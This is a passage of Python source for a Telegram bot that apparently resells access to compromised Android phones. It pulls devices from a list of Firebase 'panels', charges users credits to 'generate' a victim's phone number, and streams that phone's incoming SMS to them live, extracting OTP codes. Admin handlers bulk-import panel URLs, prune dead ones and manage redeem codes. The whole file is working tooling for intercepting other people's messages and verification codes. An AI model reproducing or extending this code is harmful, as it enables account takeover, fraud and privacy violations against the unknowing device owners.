            global_fb_list.append((u, tag))
            added.append(tag)
        if added:
            _save_global_firebases()
            asyncio.create_task(refresh_global_device_cache())
        await msg.edit_text(
            f"📥 *Bulk Firebase Import Done*\n\n• Found URLs: `{len(urls)}`\n• Added: `{len(added)}` ({', '.join(added) if added else 'None'})",
            parse_mode="Markdown", reply_markup=admin_panel_kb()
        )
        return

    # ---------- REVOKE / BAN USER ----------
    if action == "revoke_ban":
        context.user_data.pop("admin_action", None)
        parts = text.split()
        try:
            target_uid = int(parts[0].strip())
        except Exception:
            await update.message.reply_text("❌ Invalid user ID. Example: `123456789 ban` ya `123456789 revoke`", parse_mode="Markdown", reply_markup=admin_panel_kb())
            return
        mode_cmd = parts[1].lower() if len(parts) > 1 else "both"
        if mode_cmd == "unban":
            banned_users.discard(target_uid)
        if mode_cmd in ("ban", "both"):
            banned_users.add(target_uid)
        if mode_cmd in ("revoke", "both"):
            revoke_access(target_uid)
        stop_sms_monitor(target_uid)
        _save_all_data_single_file()
        await update.message.reply_text(
            f"🚫 *Action Applied*\n\n• User: `{target_uid}`\n• Mode: `{mode_cmd}`\n• Banned: `{target_uid in banned_users}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb()
        )
        return

    # ---------- RESTORE JSON FALLBACK ----------
    if action == "restore_json":
        await update.message.reply_text(
            "⚠️ Kripya `.json` backup file attach karke bhejein.",
            reply_markup=admin_back_kb(),
        )
        return

    # ---------- SET WELCOME IMAGE (URL) ----------
    if action == "set_welcome_img":
        if not text.startswith(("http://", "https://")):
            await update.message.reply_text(
                "❌ Direct photo bhejein ya valid `https://...` image link bhejein.",
                parse_mode="Markdown",
                reply_markup=admin_back_kb(),
            )
            return
        _save_welcome_image(text)
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ *Welcome Image Updated (URL)*\n\n`{text}`",
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(),
        )
        return

    # ---------- ADD FIREBASE ----------
    if action == "add_firebase":
        url = normalize_fb_url(text)
        if not url:
            await update.message.reply_text("❌ Invalid Firebase URL.")
            return
        if any(u == url for u, _ in global_fb_list):
            await update.message.reply_text("⚠️ Already added.", reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        if len(global_fb_list) >= MAX_FIREBASES:
            await update.message.reply_text(f"❌ Max {MAX_FIREBASES}.",
                                            reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        msg = await update.message.reply_text("⏳ Validating Firebase...")
        session = await get_shared_session()
        clients, _ = await _try_fetch_clients(session, url)
        ok = bool(clients)
        if not ok:
            await msg.edit_text("❌ FIREBASE DEAD / empty.", reply_markup=admin_back_kb())
            return
        new_tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((url, new_tag))
        _save_global_firebases()
        context.user_data.pop("admin_action", None)
        await refresh_global_device_cache()
        online = offline = fresh = old = 0
        try:
            online, offline, fresh, old = await fetch_counts_and_freshness_from_one(url, new_tag)
        except Exception:
            pass
        await msg.edit_text(
            f"✅ *Firebase Added*\n\n🔗 `{new_tag}`\n"
            f"🟢 Online: `{online}`\n🔴 Offline: `{offline}`\n"
            f"🆕 Fresh: `{fresh}`  |  📜 Old: `{old}`\n"
            f"📊 Panels: {len(global_fb_list)}/{MAX_FIREBASES}",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- ADD CHANNEL ----------
    if action == "add_channel":
        username = text
        if username.startswith("https://t.me/"):
            username = "@" + username.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
        if not re.fullmatch(r"@[A-Za-z0-9_]{5,32}", username):
            await update.message.reply_text(
                "❌ Valid public channel username bhejein, example: @mychannel")
            return
        if any(str(c.get("id")).lower() == username.lower() for c in REQUIRED_CHANNELS):
            await update.message.reply_text("⚠️ Yeh channel already added hai.",
                                            reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        try:
            chat = await context.bot.get_chat(username)
            title = chat.title or username
        except Exception as exc:
            logger.warning("admin channel validation failed: %s", exc)
            await update.message.reply_text(
                "❌ Channel nahi mila ya bot ko access nahi hai.")
            return
        REQUIRED_CHANNELS.append({
            "id": username,
            "label": title,
            "url": f"https://t.me/{username.lstrip('@')}",
        })
        _save_required_channels()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ Force-join channel added: *{title}*",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- BROADCAST ----------
    if action == "broadcast":
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            ok = await _safe_send_flood(context.bot, target_uid, text)
            if ok:
                sent += 1
            else:
                failed += 1
        await update.message.reply_text(
            f"📢 Broadcast complete.\n\n✅ Sent: {sent}\n❌ Failed: {failed}",
            reply_markup=admin_panel_kb())
        return



# ============================================================
# MAXIMUM ANTI-SPAM ENGINE + PERSISTENT REPLY KEYBOARD
# ============================================================
SPAM_WINDOW_SEC = 5.0
SPAM_MAX_HITS = 6
SPAM_TEMP_BAN_SEC = 30.0
GEN_COOLDOWN_SEC = 5.0

_user_hit_timestamps: Dict[int, List[float]] = {}
_user_spam_until: Dict[int, float] = {}
_user_gen_last_ts: Dict[int, float] = {}
_user_inflight_locks: Dict[int, bool] = {}

BTN_GEN_NUMBER = "🎲 Generate Number"
BTN_MY_ACCOUNT = "👤 My Account"
BTN_REDEEM_CODE = "🎟️ Redeem Code"
BTN_TOP_REF = "🏆 Top Referrers"
BTN_LAST_SMS = "📩 Last 5 SMS"
BTN_REFRESH_SMS = "🔄 Refresh SMS"
BTN_STOP_MON = "⛔ Stop Monitor"
BTN_MAIN_MENU = "🏠 Main Menu"
BTN_ADMIN_PANEL = "🛠 Admin Panel"


def main_reply_kb(uid: int = 0) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton(BTN_GEN_NUMBER)],
        [KeyboardButton(BTN_MY_ACCOUNT), KeyboardButton(BTN_REDEEM_CODE)],
        [KeyboardButton(BTN_TOP_REF), KeyboardButton(BTN_LAST_SMS)],
        [KeyboardButton(BTN_REFRESH_SMS), KeyboardButton(BTN_STOP_MON)],
        [KeyboardButton(BTN_MAIN_MENU)],
    ]
    if uid in ADMIN_IDS:
        rows.append([KeyboardButton(BTN_ADMIN_PANEL)])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)


def _anti_spam_check(uid: int, is_gen: bool = False) -> Tuple[bool, str]:
    if uid in ADMIN_IDS:
        return True, ""
    now = time.monotonic()

    blocked_until = _user_spam_until.get(uid, 0.0)
    if now < blocked_until:
        rem = int(blocked_until - now) + 1
        return False, f"🚫 Spam detected! {rem}s baad try karo."

    hits = [t for t in _user_hit_timestamps.get(uid, []) if (now - t) <= SPAM_WINDOW_SEC]
    hits.append(now)
    _user_hit_timestamps[uid] = hits[-20:]
    if len(hits) >= SPAM_MAX_HITS:
        _user_spam_until[uid] = now + SPAM_TEMP_BAN_SEC
        _user_hit_timestamps[uid] = []
        return False, f"🚫 Too many requests! {int(SPAM_TEMP_BAN_SEC)}s cooldown applied."

    if is_gen:
        last_g = _user_gen_last_ts.get(uid, 0.0)
        if (now - last_g) < GEN_COOLDOWN_SEC:
            rem_g = round(GEN_COOLDOWN_SEC - (now - last_g), 1)
            return False, f"⏳ Number generation cooldown: {rem_g}s baad try karo."
        _user_gen_last_ts[uid] = now
    else:
        rem_act = _check_and_set_cooldown(uid, cooldown=2.5)
        if rem_act > 0:
            return False, f"⏳ Slow down! {rem_act}s wait karo."

    return True, ""


async def _run_generate_number_core(bot, chat_id: int, uid: int, first_name: str, context: ContextTypes.DEFAULT_TYPE):
    if _user_inflight_locks.get(uid):
        await bot.send_message(chat_id=chat_id, text="⏳ Pehle wala request process ho raha hai...", reply_markup=main_reply_kb(uid))
        return
    _user_inflight_locks[uid] = True
    try:
        sess = await _ensure_session(uid)
        if not global_fb_list:
            await bot.send_message(
                chat_id=chat_id,
                text="⚠️ Abhi koi Firebase panel active nahi hai.",
                reply_markup=main_reply_kb(uid),
            )
            return

        if uid not in ADMIN_IDS and get_credits(uid) <= 0:
            await bot.send_message(
                chat_id=chat_id,
                text=_bold_blockquote(
                    "⚠️ 𝗜𝗡𝗦𝗨𝗙𝗙𝗜𝗖𝗜𝗘𝗡𝗧 𝗖𝗥𝗘𝗗𝗜𝗧𝗦\n\n"
                    "💎 Aapke paas 0 credits hain.\n"
                    f"🎁 1 Refer = +{REFERRAL_CREDITS} Credits ya /redeem CODE use karo.\n"
                    f"🔗 Link: <code>https://t.me/{BOT_USERNAME}?start=ref_{uid}</code>"
                ),
                parse_mode="HTML",
                reply_markup=main_reply_kb(uid),
            )
            return

        devices = dict(global_device_cache.get("devices") or {})
        sess["fb_list"] = list(global_fb_list)

        if not devices:
            shuffled_fbs = list(global_fb_list)
            random.shuffle(shuffled_fbs)
            for step in (2, 4, 6):
                if not shuffled_fbs:
                    break
                chunk = shuffled_fbs[:step]
                shuffled_fbs = shuffled_fbs[step:]
                devices = await fetch_devices_all_firebases(chunk, only_online=True, max_per_fb=3)
                if devices:
                    break
                gc.collect()
                await asyncio.sleep(0.15)
            while not devices and shuffled_fbs:
                chunk = shuffled_fbs[:4]
                shuffled_fbs = shuffled_fbs[4:]
                devices = await fetch_devices_all_firebases(chunk, only_online=True, max_per_fb=3)
                if devices:
                    break
                gc.collect()
                await asyncio.sleep(0.25)
            if devices:
                global_device_cache["devices"] = dict(list(devices.items())[:50])
                global_device_cache["updated_at"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        if not devices:
            await bot.send_message(
                chat_id=chat_id,
                text="⚠️ Abhi kisi panel mein online number nahi mila. Thodi der baad try karo.",
                reply_markup=main_reply_kb(uid),
            )
            return

        if uid not in ADMIN_IDS and not deduct_credit(uid, 1):
            await bot.send_message(
                chat_id=chat_id,
                text="⚠️ 0 Credits Remaining! Refer friends ya /redeem CODE use karo.",
                reply_markup=main_reply_kb(uid),
            )
            return

        device_id, info = random.choice(list(devices.items()))
        sess["devices"] = {device_id: info}
        sess["current_device"] = device_id
        sess["mode"] = "online"

        tag = info.get("fb_tag", "?")
        real_cid = info.get("real_cid", device_id)
        phone = info.get("phone") or "N/A"
        raw = info.get("raw") or {}
        network = raw.get("network") or raw.get("operator") or "—"
        android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
        battery = raw.get("battery") or raw.get("batteryLevel") or "—"
        if isinstance(battery, (int, float)):
            battery = f"{int(battery)}%"

        stop_sms_monitor(uid)

        baseline_fingerprints = set()
        try:
            baseline_pairs = await fetch_last_sms(info.get("fb_url", ""), real_cid, limit=50)
            baseline_fingerprints = {_msg_fingerprint(key, message) for key, message in baseline_pairs}
        except Exception:
            pass

        start_sms_monitor(
            bot, uid, chat_id, device_id, unlimited=True,
            baseline_fingerprints=baseline_fingerprints,
            fb_url=info.get("fb_url", ""),
        )

        msg_txt = (
            f"🎲 *NUMBER GENERATED*\n\n"
            f"📞 Phone: `{phone}`\n"
            f"📱 Device: `{real_cid}`\n"
            f"🌐 Panel: `{tag}`\n"
            f"📶 Network: {network} | 🤖 {android} | 🔋 {battery}\n"
            f"💎 Credits Left: `{format_remaining_time(uid)}` (-1)\n\n"
            f"✅ Live OTP Monitor ON (neeche Reply Keyboard se SMS check/stop karo)."
        )
        await _safe_reply_md(
            type("DummyMsg", (), {"reply_text": lambda self, t, parse_mode=None, reply_markup=None: bot.send_message(chat_id=chat_id, text=t, parse_mode=parse_mode, reply_markup=reply_markup)})(),
            msg_txt,
            reply_markup=main_reply_kb(uid),
        )
    finally:
        _user_inflight_locks[uid] = False


async def _send_last_sms_reply_kb(bot, chat_id: int, uid: int):
    sess = await _ensure_session(uid)
    dev_id = sess.get("current_device") or (sms_monitor_state.get(uid) or {}).get("device_id") or ""
    if not dev_id:
        await bot.send_message(chat_id=chat_id, text="⚠️ Pehle '🎲 Generate Number' dabao.", reply_markup=main_reply_kb(uid))
        return
    info = (sess.get("devices") or {}).get(dev_id, {})
    tag, real_cid = _parse_prefixed(dev_id)
    fb_url = info.get("fb_url") or (sms_monitor_state.get(uid) or {}).get("fb_url") or _find_fb_url_by_tag(uid, tag) or ""
    if not fb_url:
        await bot.send_message(chat_id=chat_id, text="⚠️ Panel URL nahi mila. Dobara Generate Number dabao.", reply_markup=main_reply_kb(uid))
        return
    pairs = await fetch_last_sms(fb_url, real_cid, limit=FB_MESSAGES_LIMIT)
    if not pairs:
        await bot.send_message(chat_id=chat_id, text=f"📭 Koi SMS nahi mila ({tag} | {real_cid}).", reply_markup=main_reply_kb(uid))
        return
    out = [f"📩 LAST {len(pairs)} SMS ({tag} | {real_cid})"]
    for idx, (ts_k, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m) or "(no body)"
        when = _extract_msg_time(m, ts_k)
        otp = _extract_otp(body)
        line = f"\n{idx}. From: {sender}\nTime: {when}\nMsg: {body[:220]}"
        if otp:
            line += f"\n🔑 OTP: {otp}"
        out.append(line)
    await bot.send_message(chat_id=chat_id, text="\n".join(out)[:3500], reply_markup=main_reply_kb(uid))

async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    msg = update.effective_message
    if not user or not msg:
        return
    if context.user_data.get("admin_action"):
        await admin_text_input(update, context)
        return
    if "force_join_captcha" in context.user_data:
        await captcha_input(update, context)
        return
    if context.user_data.get("awaiting_redeem"):
        code_val = (msg.text or "").strip()
        if code_val in REPLY_KB_LABELS:
            return
        context.user_data.pop("awaiting_redeem", None)
        if not code_val:
            await msg.reply_text("⚠️ Kripya valid redeem code bhejein.", reply_markup=main_reply_kb(user.id))
            return
        try:
            ok, res_msg = claim_redeem_code(user.id, code_val)
        except Exception as exc:
            logger.error("claim_redeem_code error: %s", exc)
            ok, res_msg = False, "❌ Redeem code process karne mein error aaya."
        try:
            await msg.reply_text(res_msg, parse_mode="HTML", reply_markup=main_reply_kb(user.id))
        except Exception:
            plain = res_msg.replace("<code>", "").replace("</code>", "").replace("<b>", "").replace("</b>", "")
            await msg.reply_text(plain, reply_markup=main_reply_kb(user.id))
        return


# ============================================================
# SMS MONITOR
# ============================================================
async def _delete_monitor_messages(bot, uid: int, chat_id: int, message_ids=None):
    state = sms_monitor_state.get(uid, {})
    ids = list(message_ids if message_ids is not None
               else state.get("sent_message_ids", []))
    if not ids:
        return
    for message_id in ids:
        try:
            await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception as exc:
            logger.info("could not delete SMS %s: %s", message_id, exc)
    if message_ids is None:
        state["sent_message_ids"] = []


async def _delete_monitor_status_message(bot, uid: int, chat_id: int):
    state = sms_monitor_state.get(uid, {})
    message_id = state.get("monitor_message_id")
    if not message_id:
        return
    try:
        await bot.delete_message(chat_id=chat_id, message_id=message_id)
    except Exception as exc:
        logger.info("could not delete monitor status %s: %s", message_id, exc)
    state.pop("monitor_message_id", None)


def touch_sms_monitor(uid: int):
    state = sms_monitor_state.get(uid)
    if state:
        state["last_activity"] = time.monotonic()


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    state = sms_monitor_state.get(uid)
    if state:
        bot = state.get("bot")
        chat_id = state.get("chat_id")
        if bot and chat_id:
            message_ids = list(state.get("sent_message_ids", []))
            if message_ids:
                asyncio.create_task(_delete_monitor_messages(bot, uid, chat_id, message_ids))
            asyncio.create_task(_delete_monitor_status_message(bot, uid, chat_id))
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "receivedTime", "sentTime",
                  "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


async def _sms_monitor_loop(bot, uid: int, chat_id: int, device_id: str,
                             unlimited: bool = False,
                             baseline_fingerprints=None,
                             fb_url: str = "", task_token=None, state: dict = None):
    started = time.monotonic()
    seen_fingerprints = set(baseline_fingerprints or ())
    session = await get_shared_session()
    real_cid = device_id
    resolved_fb_url = fb_url
    stop_reason = None
    try:
        tag, real_cid = _parse_prefixed(device_id)
        if not resolved_fb_url:
            resolved_fb_url = (
                (state or {}).get("fb_url")
                or sms_monitor_state.get(uid, {}).get("fb_url")
                or _find_fb_url_by_tag(uid, tag))
        if not resolved_fb_url:
            return
        url_with_query = build_fb_endpoint(
            resolved_fb_url, f"messages/{real_cid}",
            query='orderBy="$key"&limitToLast=15')
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")
        while True:
            if not unlimited and (time.monotonic() - started >= SMS_MONITOR_DURATION):
                break
            current_state = sms_monitor_state.get(uid)
            if current_state is None or current_state is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                last_activity = current_state.get("last_activity", started)
                if (time.monotonic() - last_activity) >= SMS_MONITOR_IDLE_TIMEOUT:
                    stop_reason = "idle"
                    break
            if uid not in ADMIN_IDS and not has_access(uid):
                stop_reason = "revoked"
                break
            data, status, err = await fb_get_json(session, url_with_query,
                                                   retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                data, status, err = await fb_get_json(session, url_plain,
                                                       retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue
            pairs = _newest_with_keys(data, limit=50)
            current_fps = [(k, m, _msg_fingerprint(k, m)) for k, m in pairs]
            new_msgs = [(k, m, fp) for k, m, fp in current_fps
                        if fp not in seen_fingerprints]
            new_msgs.sort(key=lambda x: str(x[0]))
            for ts_key, m, fp in new_msgs:
                sender = _extract_msg_sender(m)
                body = _extract_msg_body(m)
                if not body:
                    body = "(no message body)"
                when = _extract_msg_time(m, ts_key).replace(" | ", " • ")
                otp = _extract_otp(body)
                alert_lines = [
                    "💬 ʟɪᴠᴇ ꜱᴍꜱ ʀᴇᴄᴇɪᴠᴇᴅ!",
                    "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                    "",
                    f"📱 ꜰrom: {sender}",
                    f"⏱️ ᴛime: {when}",
                    "",
                    f"{body}",
                ]
                if otp:
                    alert_lines.extend(["", f"🔑 ᴏᴛᴘ ᴅᴇᴛᴇᴄᴛᴇᴅ: `{otp}`"])
                alert_text = "\n".join(alert_lines)
                try:
                    sent_message = await bot.send_message(
                        chat_id=chat_id,
                        text=_bold_blockquote(alert_text),
                        parse_mode="HTML")
                    seen_fingerprints.add(fp)
                    state = sms_monitor_state.get(uid)
                    if state is not None and state is current_state:
                        state.setdefault("sent_message_ids", []).append(
                            sent_message.message_id)
                except Exception as e:
                    logger.error("[SMS MONITOR] notify error uid=%s err=%r",
                                 uid, e, exc_info=True)
            if len(seen_fingerprints) > 500:
                seen_fingerprints = set(fp for _, _, fp in current_fps)
            await asyncio.sleep(SMS_MONITOR_INTERVAL)

        if not unlimited:
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=("⏱️ *SMS Monitor Auto-Stopped*\n\n"
                          "✅ Time poora ho gaya.\n"
                          "▶️ Dobara GENERATE NUMBER dabao."),
                    parse_mode="Markdown", reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"auto-stop notify: {e}")
        elif stop_reason == "idle":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⏱️ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗔𝗨𝗧𝗢-𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝟭𝟬 𝗺𝗶𝗻𝘂𝘁𝗲𝘀 𝘀𝗲 𝗸𝗼𝗶 𝗯𝘂𝘁𝘁𝗼𝗻 𝗻𝗮𝗵𝗶 𝗱𝗮𝗯𝗮𝘆𝗮\n\n"
                        "🔄 𝗔𝗰𝗰𝗲𝘀𝘀 𝗮𝗴𝗮𝗶𝗻 𝗸𝗲 𝗹𝗶𝘆𝗲 /start 𝗱𝗮𝗯𝗮𝗼 𝗮𝘂𝗿 𝗻𝗮𝘆𝗮 𝗺𝗼𝗻𝗶𝘁𝗼𝗿 𝘀𝘁𝗮𝗿𝘁 𝗸𝗮𝗿𝗼."),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"idle-stop notify: {e}")
        elif stop_reason == "revoked":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗿𝗲𝘃𝗼𝗸𝗲𝗱.\n\n"
                        "🔗 𝗥𝗲𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝗮𝗻𝗱 𝘀𝗲𝗻𝗱 /start"),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"revoke-stop notify: {e}")
    except asyncio.CancelledError:
        raise
    except Exception as e:
        logger.error("[SMS MONITOR] crashed uid=%s err=%r", uid, e, exc_info=True)
    finally:
        pass
        current_state = sms_monitor_state.get(uid)
        if current_state is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)



MAX_CONCURRENT_MONITORS = 8

def _enforce_monitor_cap():
    if len(sms_monitor_state) < MAX_CONCURRENT_MONITORS:
        return
    candidates = [
        (st.get("last_activity", 0.0), u)
        for u, st in list(sms_monitor_state.items())
        if u not in ADMIN_IDS
    ]
    candidates.sort()
    while len(sms_monitor_state) >= MAX_CONCURRENT_MONITORS and candidates:
        _, oldest_uid = candidates.pop(0)
        stop_sms_monitor(oldest_uid)

def start_sms_monitor(bot, uid: int, chat_id: int, device_id: str,
                       unlimited: bool = False, baseline_fingerprints=None,
                       fb_url: str = ""):
    stop_sms_monitor(uid)
    _enforce_monitor_cap()
    task_token = object()
    now = time.monotonic()
    state = {
        "device_id": device_id, "chat_id": chat_id,
        "sent_message_ids": [], "bot": bot, "unlimited": unlimited,
        "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url, "task_token": task_token,
        "last_activity": now,
    }
    sms_monitor_state[uid] = state
    task = asyncio.create_task(_sms_monitor_loop(
        bot, uid, chat_id, device_id, unlimited=unlimited,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=fb_url, task_token=task_token, state=state))
    sms_monitor_tasks[uid] = task
    logger.info("[SMS MONITOR] started uid=%s device=%s fb_url=%s baseline_count=%d",
                uid, device_id, fb_url, len(baseline_fingerprints or ()))


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        parts = device_id.split("|", 1)
        return parts[0], parts[1]
    return "", device_id


def _find_fb_url_by_tag(uid: int, tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    sess = user_sessions.get(uid)
    if sess:
        for url, t in sess.get("fb_list", []):
            if t == tag:
                return url
    return None


# ============================================================
# ADMIN CALLBACKS
# ============================================================
def _admin_only(uid: int) -> bool:
    return uid in ADMIN_IDS


async def _admin_show_firebases(q):
    text = _build_admin_fb_text()
    await _safe_edit_callback_message(
        q, text, parse_mode="Markdown", reply_markup=admin_firebases_kb()
    )
    target_bot = bot_instance
    if target_bot and q.message:
        await _start_admin_panel_live_task(
            target_bot, q.from_user.id, q.message.chat_id, q.message.message_id)


async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list, maintenance_mode, captcha_enabled, _last_refresh_time
    q = update.callback_query
    uid = q.from_user.id
    if not _admin_only(uid):
        await q.answer("Admin only.", show_alert=True)
        return
    try:
        await q.answer()
    except Exception:
        pass
    data = q.data

    if not (data == "admin_manage_fb"
            or data.startswith("admin_fb_refresh:")
            or data.startswith("admin_fb_info:")
            or data.startswith("admin_fb_delete:")):
        _stop_admin_panel_live_task(uid)


    if data == "admin_bulk_fb":
        context.user_data["admin_action"] = "bulk_fb"
        await _safe_edit_callback_message(q, 
            "📥 *Bulk Add Firebases*\n\nMultiple Firebase URLs kisi bhi format mein paste karein ya `.txt` file bhejein.",
            parse_mode="Markdown", reply_markup=admin_back_kb()
        )
        return

    if data == "admin_revoke_ban":
        context.user_data["admin_action"] = "revoke_ban"
        await _safe_edit_callback_message(q, 
            "🚫 *Revoke / Ban User*\n\nBhejein: `<user_id> [revoke|ban|both]`\nExample: `123456789 both` ya `123456789 unban`",
            parse_mode="Markdown", reply_markup=admin_back_kb()
        )
        return

    if data == "admin_clean_dead_fb":
        before = len(global_fb_list)
        if dead_fb_tags:
            global_fb_list = [(u, t) for u, t in global_fb_list if t not in dead_fb_tags]
            dead_fb_tags.clear()
            _retag_global_firebases()
            _save_global_firebases()
            await refresh_global_device_cache()
        removed_cnt = before - len(global_fb_list)
        await _safe_edit_callback_message(q, 
            f"🧹 *Dead Firebases Cleaned*\n\nRemoved: `{removed_cnt}`\nRemaining: `{len(global_fb_list)}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb()
        )
        return



    if data == "admin_set_welcome_img":
        context.user_data["admin_action"] = "set_welcome_img"
        await _safe_edit_callback_message(q, 
            "🖼️ *Set Welcome Image*\n\nApni **photo directly bhejein** ya **image URL (`https://...`)** paste karein.",
            parse_mode="Markdown",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_restore_data":
        context.user_data["admin_action"] = "restore_json"
        await _safe_edit_callback_message(q, 
            "📥 *Restore Backup (.json)*\n\nExport ki gayi `bot_all_data.json` file bhejein.",
            parse_mode="Markdown", reply_markup=admin_back_kb()
        )
        return

    if data == "admin_export_data":
        _save_all_data_single_file()
        try:
            with open(ALL_DATA_FILE, "rb") as df:
                await context.bot.send_document(
                    chat_id=q.message.chat_id,
                    document=df,
                    filename=os.path.basename(ALL_DATA_FILE),
                    caption="📤 Single Consolidated Data Backup"
                )
        except Exception as exc:
            await _safe_edit_callback_message(q, f"❌ Export failed: {exc}", reply_markup=admin_panel_kb())
        return

    # ---------- REDEEM CODES MENU ----------
    if data == "admin_redeem_menu":
        active_lines = []
        for c_key, c_val in list(REDEEM_CODES_DB.items())[:15]:
            used_n = len(c_val.get("used_by", []))
            max_n = int(c_val.get("max_uses", 1))
            cr_n = int(c_val.get("credits", 1))
            active_lines.append(f"• `{c_key}` → `{cr_n}` credits (`{used_n}/{max_n}` used)")
        list_txt = "\n".join(active_lines) if active_lines else "Koi active code nahi hai."
        await _safe_edit_callback_message(
            q,
            f"🎟️ *Redeem Codes Manager*\n\n{list_txt}",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [styled_button("➕ CREATE REDEEM CODE", "admin_create_redeem", "success")],
                [styled_button("🗑 CLEAR USED CODES", "admin_clear_redeems", "danger")],
                [styled_button("🔙 ADMIN PANEL", "admin_back", "primary")],
            ]),
        )
        return

    if data == "admin_create_redeem":
        context.user_data["admin_action"] = "create_redeem"
        await _safe_edit_callback_message(
            q,
            "➕ *Create Redeem Code*\n\n"
            "Format bhejein: `<CODE> <CREDITS> <MAX_USES>`\n"
            "• Custom code: `VIP5 5 20` (20 users ko 5 credits)\n"
            "• Random code: `AUTO 3 50` (50 users ko 3 credits)",
            parse_mode="Markdown",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_clear_redeems":
        before_r = len(REDEEM_CODES_DB)
        for k_c in list(REDEEM_CODES_DB.keys()):
            if len(REDEEM_CODES_DB[k_c].get("used_by", [])) >= int(REDEEM_CODES_DB[k_c].get("max_uses", 1)):
                REDEEM_CODES_DB.pop(k_c, None)
        _save_all_data_single_file(force=True)
        await _safe_edit_callback_message(
            q,
            f"🧹 Cleared `{before_r - len(REDEEM_CODES_DB)}` exhausted codes.",
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(),
        )
        return

    # ---------- GIFT ACCESS MENU ----------
    if data == "admin_gift_access":
        await _safe_edit_callback_message(q, 
            "🎁 *Gift Access*\n\n"
            "Kaise gift karna hai?\n\n"
            "👤 *Single User* — ek user ko credits gift karo\n"
            "👥 *All Users* — sabhi users ko same credits gift karo\n\n"
            "Neeche se option chuno:",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_single":
        context.user_data["admin_action"] = "gift_single"
        await _safe_edit_callback_message(q, 
            "👤 *Gift Single User*\n\n"
            "Format bhejein:\n"
            "`<user_id> <credits>`\n\n"
            "Example:\n"
            "`123456789 5`\n\n"
            "Iska matlab: user 123456789 ko 5 credits milenge.\n\n"
            "📌 *Whole numbers bhejein* (e.g. `5` ya `10`)",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_all":
        context.user_data["admin_action"] = "gift_all"
        total_known = len(
            (set(known_users) | {int(k) for k in REFERRAL_DB.keys() if str(k).isdigit()})
            - set(ADMIN_IDS)
        )
        await _safe_edit_callback_message(q, 
            "👥 *Gift All Users*\n\n"
            f"Sirf credits number likh kar bhejein.\n"
            f"Total users: `{total_known}`\n\n"
            "Example:\n"
            "`5`\n\n"
            "Iska matlab: sabhi users ko 5 credits milenge.\n\n"
            "📌 *Whole numbers bhejein* (e.g. `5` ya `10`)",
